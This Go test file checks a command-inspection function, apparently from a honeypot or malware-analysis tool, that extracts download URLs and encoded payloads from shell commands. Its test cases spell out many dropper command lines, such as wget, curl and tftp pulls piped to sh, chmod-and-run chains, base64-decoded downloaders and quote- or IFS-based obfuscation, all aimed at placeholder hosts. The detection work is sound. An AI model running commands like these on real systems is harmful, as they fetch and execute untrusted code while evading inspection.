package artifacts

import (
	"encoding/base64"
	"fmt"
	"strings"
	"testing"

	"github.com/stretchr/testify/assert"
	"github.com/stretchr/testify/require"
)

func TestInspectCommand_URLs(t *testing.T) {
	encoded := base64.StdEncoding.EncodeToString([]byte("#!/bin/sh\nwget http://192.0.2.1/a.sh\n"))

	tests := []struct {
		name    string
		command string
		want    []string
	}{
		// Plain downloads.
		{"wget", "wget http://192.0.2.1/a.sh", []string{"http://192.0.2.1/a.sh"}},
		{"wget without scheme", "wget 192.0.2.1/a.sh", []string{"http://192.0.2.1/a.sh"}},
		{"wget with output file", "wget -q -O /tmp/x.sh http://192.0.2.1/a.sh", []string{"http://192.0.2.1/a.sh"}},
		{"wget output is not a host", "wget -O a.sh 192.0.2.1:8080/a", []string{"http://192.0.2.1:8080/a"}},
		{"wget to stdout", "wget -qO- http://example.com/i | sh", []string{"http://example.com/i"}},
		{"wget dash after url", "wget http://example.com/i -O- | sh", []string{"http://example.com/i"}},
		{"wget long option", "wget --output-document out.sh --tries=3 http://example.com/i", []string{"http://example.com/i"}},
		{"wget input list", "wget -i http://example.com/list", []string{"http://example.com/list"}},
		{"curl", "curl -fsSL https://example.com/install.sh", []string{"https://example.com/install.sh"}},
		{"curl grouped output option", "curl -sSLo out.sh https://example.com/i", []string{"https://example.com/i"}},
		{"curl url option", "curl --url example.com/i -o x", []string{"http://example.com/i"}},
		{"curl attached url option", "curl --url=https://example.com/i", []string{"https://example.com/i"}},
		{"curl ignores referer and proxy", "curl -e http://ref.example.com -x http://proxy.example.com:3128 http://192.0.2.1/a", []string{"http://192.0.2.1/a"}},
		{"curl header value", "curl -H 'Host: example.org' http://192.0.2.1/a", []string{"http://192.0.2.1/a"}},
		{"fetch", "fetch -o /tmp/a http://192.0.2.1/a", []string{"http://192.0.2.1/a"}},
		{"ipv6", "wget http://[2001:db8::1]:8080/a", []string{"http://[2001:db8::1]:8080/a"}},
		{"hexadecimal address", "wget 0xC0000201/a", []string{"http://0xC0000201/a"}},
		{"decimal address", "curl 3221225985/a", []string{"http://3221225985/a"}},
		{"credentials in url", "wget ftp://user:pass@192.0.2.1/a", []string{"ftp://user:pass@192.0.2.1/a"}},
		{"query with ampersand", "wget 'http://192.0.2.1/a?x=1&y=2'", []string{"http://192.0.2.1/a?x=1&y=2"}},

		// Clients that take host and file separately.
		{"tftp busybox", "tftp -g -l out -r a.sh 192.0.2.1", []string{"tftp://192.0.2.1/a.sh"}},
		{"tftp grouped", "tftp -gr a.sh 192.0.2.1 6969", []string{"tftp://192.0.2.1:6969/a.sh"}},
		{"tftp -c get", "tftp 192.0.2.1 -c get a.sh", []string{"tftp://192.0.2.1/a.sh"}},
		{"tftp windows", "tftp -i 192.0.2.1 GET a.exe b.exe", []string{"tftp://192.0.2.1/a.exe"}},
		{"ftpget", "ftpget -v -u anonymous -p anonymous -P 2121 192.0.2.1 local remote/a.sh", []string{"ftp://192.0.2.1:2121/remote/a.sh"}},
		{"ftp host", "ftp -n 192.0.2.1 2121", []string{"ftp://192.0.2.1:2121/"}},
		{"ftp session", "ftp -n <<EOF\nopen 192.0.2.1\nuser a b\nget one.sh\nget two.sh\nEOF", []string{"ftp://192.0.2.1/one.sh", "ftp://192.0.2.1/two.sh"}},

		// Chains and wrappers.
		{"busybox", "/bin/busybox wget http://192.0.2.1/a", []string{"http://192.0.2.1/a"}},
		{"absolute path", "/usr/bin/wget http://192.0.2.1/a", []string{"http://192.0.2.1/a"}},
		{"sudo", "sudo -u root nohup wget http://192.0.2.1/a &", []string{"http://192.0.2.1/a"}},
		{"timeout", "timeout -s KILL 10 curl http://192.0.2.1/a", []string{"http://192.0.2.1/a"}},
		{"chain", "cd /tmp || cd /var/run; wget http://192.0.2.1/a; chmod 777 a; ./a; curl -O http://192.0.2.1/b && sh b", []string{"http://192.0.2.1/a", "http://192.0.2.1/b"}},
		{"no spaces", "cd /tmp;wget http://192.0.2.1/a||curl http://192.0.2.1/a>a", []string{"http://192.0.2.1/a"}},
		{"redirections", "wget http://192.0.2.1/a >/dev/null 2>&1", []string{"http://192.0.2.1/a"}},
		{"redirect target is not a host", "curl http://192.0.2.1/a > out.sh", []string{"http://192.0.2.1/a"}},
		{"both outputs redirected", "wget http://192.0.2.1/a &> log.txt; curl http://192.0.2.1/b", []string{"http://192.0.2.1/a", "http://192.0.2.1/b"}},
		{"sh -c", `sh -c "wget http://192.0.2.1/a"`, []string{"http://192.0.2.1/a"}},
		{"loop", "for i in 1 2; do wget http://192.0.2.1/a; done", []string{"http://192.0.2.1/a"}},
		{"condition", "if ! wget http://192.0.2.1/a; then curl http://192.0.2.1/b; fi", []string{"http://192.0.2.1/a", "http://192.0.2.1/b"}},
		{"xargs", "echo http://192.0.2.1/a | xargs wget -q", []string{"http://192.0.2.1/a"}},
		{"command substitution", `bash -c "$(curl -fsSL http://192.0.2.1/a)"`, []string{"http://192.0.2.1/a"}},
		{"backquotes", "sh `wget -qO- http://192.0.2.1/a`", []string{"http://192.0.2.1/a"}},
		{"process substitution", "bash <(curl -s http://192.0.2.1/a)", []string{"http://192.0.2.1/a"}},
		{"python", `python3 -c "import urllib.request as u; u.urlopen('http://192.0.2.1/a')"`, []string{"http://192.0.2.1/a"}},
		{"comment", "wget http://192.0.2.1/a # http://192.0.2.1/b", []string{"http://192.0.2.1/a"}},

		// Obfuscation.
		{"split quotes", `w"g"e't' http://192.0.2.1/a`, []string{"http://192.0.2.1/a"}},
		{"backslashes", `w\g\et http://192.0.2.1/a`, []string{"http://192.0.2.1/a"}},
		{"IFS", "wget${IFS}http://192.0.2.1/a", []string{"http://192.0.2.1/a"}},
		{"IFS with positional", "wget$IFS$9http://192.0.2.1/a", []string{"http://192.0.2.1/a"}},
		{"variables", "H=192.0.2.1; F=a.sh; wget http://$H/${F}", []string{"http://192.0.2.1/a.sh"}},
		{"command in variable", `c="curl -s http://192.0.2.1/a"; $c | sh`, []string{"http://192.0.2.1/a"}},
		{"hidden downloader", "$(which curl) http://192.0.2.1/a", []string{"http://192.0.2.1/a"}},
		{"eval", `eval "wget http://192.0.2.1/a"`, []string{"http://192.0.2.1/a"}},
		{"line continuation", "wget \\\nhttp://192.0.2.1/a", []string{"http://192.0.2.1/a"}},
		{"echo into shell", `echo "wget http://192.0.2.1/a" | sh`, []string{"http://192.0.2.1/a"}},
		{"echo -e into file", `echo -e "cd /tmp\nwget http://192.0.2.1/a" > run.sh`, []string{"http://192.0.2.1/a"}},
		{"base64 into shell", "echo " + encoded + " | base64 -d | sh", []string{"http://192.0.2.1/a.sh"}},
		{"base64 with printf", "printf '%s' '" + encoded + "' | base64 --decode | bash", []string{"http://192.0.2.1/a.sh"}},
		{"base64 openssl", "echo " + encoded + " | openssl base64 -d | sh", []string{"http://192.0.2.1/a.sh"}},
		{"base64 here-string", "base64 -d <<< " + encoded + " | sh", []string{"http://192.0.2.1/a.sh"}},
		{"base64 without padding", "echo " + strings.TrimRight(encoded, "=") + "|busybox base64 -d>x", []string{"http://192.0.2.1/a.sh"}},
		{"heredoc script", "cat > x.sh << 'EOF'\nwget http://192.0.2.1/a\nEOF\nsh x.sh", []string{"http://192.0.2.1/a"}},
		{"invalid bytes", "\xff\x00; wget http://192.0.2.1/a", []string{"http://192.0.2.1/a"}},

		// Things that are not downloads.
		{"empty", "", nil},
		{"no url", "uname -a; cat /proc/cpuinfo", nil},
		{"echoed url", "echo http://192.0.2.1/a", nil},
		{"unknown variable as host", "wget http://$HOST/a", nil},
		{"other scheme", "curl file:///etc/passwd", nil},
		{"local file name", "wget --help; curl --version", nil},
		{"unbalanced", "wget '; $( \" ` ${", nil},
		{"control characters", "wget 'http://192.0.2.1/a\x1b[2J'", nil},
	}
	for _, tt := range tests {
		t.Run(tt.name, func(t *testing.T) {
			assert.Equal(t, tt.want, InspectCommand(tt.command).URLs)
		})
	}
}

func TestInspectCommand_Payloads(t *testing.T) {
	binary := "\x7fELF\x00\x01synthetic"
	encoded := base64.StdEncoding.EncodeToString([]byte(binary))

	tests := []struct {
		name    string
		command string
		want    []string
	}{
		{"base64 binary", "echo " + encoded + " | base64 -d > /tmp/x", []string{binary}},
		{"heredoc", "cat <<EOF > x\nline one\nline two\nEOF", []string{"line one\nline two\n"}},
		{"heredoc with tabs", "cat <<-EOF > x\n\tline\n\tEOF", []string{"line\n"}},
		{"base64 heredoc", "base64 -d <<EOF > x\n" + encoded + "\nEOF", []string{binary}},
		{"unfinished heredoc", "cat <<EOF > x\nline one", nil},
		{"broken base64", "echo '%%%' | base64 -d", nil},
		{"base64 of an unknown file", "base64 -d /tmp/x", nil},
		{"encoding only", "echo hello | base64", nil},
		{"repeated", "echo " + encoded + "|base64 -d>a; echo " + encoded + "|base64 -d>b", []string{binary}},
	}
	for _, tt := range tests {
		t.Run(tt.name, func(t *testing.T) {
			var got []string
			for _, payload := range InspectCommand(tt.command).Payloads {
				got = append(got, string(payload))
			}
			assert.Equal(t, tt.want, got)
		})
	}
}

func TestInspectCommand_IsBounded(t *testing.T) {
	t.Run("urls", func(t *testing.T) {
		var command strings.Builder
		for n := range 100 {
			fmt.Fprintf(&command, "wget http://192.0.2.1/%d;", n)
		}
		assert.Len(t, InspectCommand(command.String()).URLs, maxURLsPerCommand)
	})
	t.Run("long url", func(t *testing.T) {
		assert.Empty(t, InspectCommand("wget http://192.0.2.1/"+strings.Repeat("a", maxURLBytes)).URLs)
	})
	t.Run("payloads", func(t *testing.T) {
		var command strings.Builder
		for n := range 20 {
			fmt.Fprintf(&command, "cat <<EOF\n%d\nEOF\n", n)
		}
		assert.Len(t, InspectCommand(command.String()).Payloads, maxPayloadsPerScript)
	})
	t.Run("variables that double", func(t *testing.T) {
		command := "A=xxxxxxxxxxxxxxxx;" + strings.Repeat("A=$A$A;", 200) + "wget http://192.0.2.1/a"
		assert.Equal(t, []string{"http://192.0.2.1/a"}, InspectCommand(command).URLs)
	})
	t.Run("deep nesting", func(t *testing.T) {
		require.NotPanics(t, func() {
			InspectCommand(strings.Repeat("$(", 50_000))
			InspectCommand(strings.Repeat("sh -c '", 10_000))
			InspectCommand(strings.Repeat("<<A ", 10_000) + "\n")
		})
	})
}

func FuzzInspectCommand(f *testing.F) {
	for _, seed := range []string{
		"wget http://192.0.2.1/a", "echo aGk= | base64 -d | sh", "cat <<EOF\nx\nEOF", "a=${b}$(c`d`)", `"\`, "2>&1 <<<", "tftp -r",
	} {
		f.Add(seed)
	}
	f.Fuzz(func(t *testing.T, command string) {
		found := InspectCommand(command)
		assert.LessOrEqual(t, len(found.URLs), maxURLsPerCommand)
		assert.LessOrEqual(t, len(found.Payloads), maxPayloadsPerScript)
	})
}
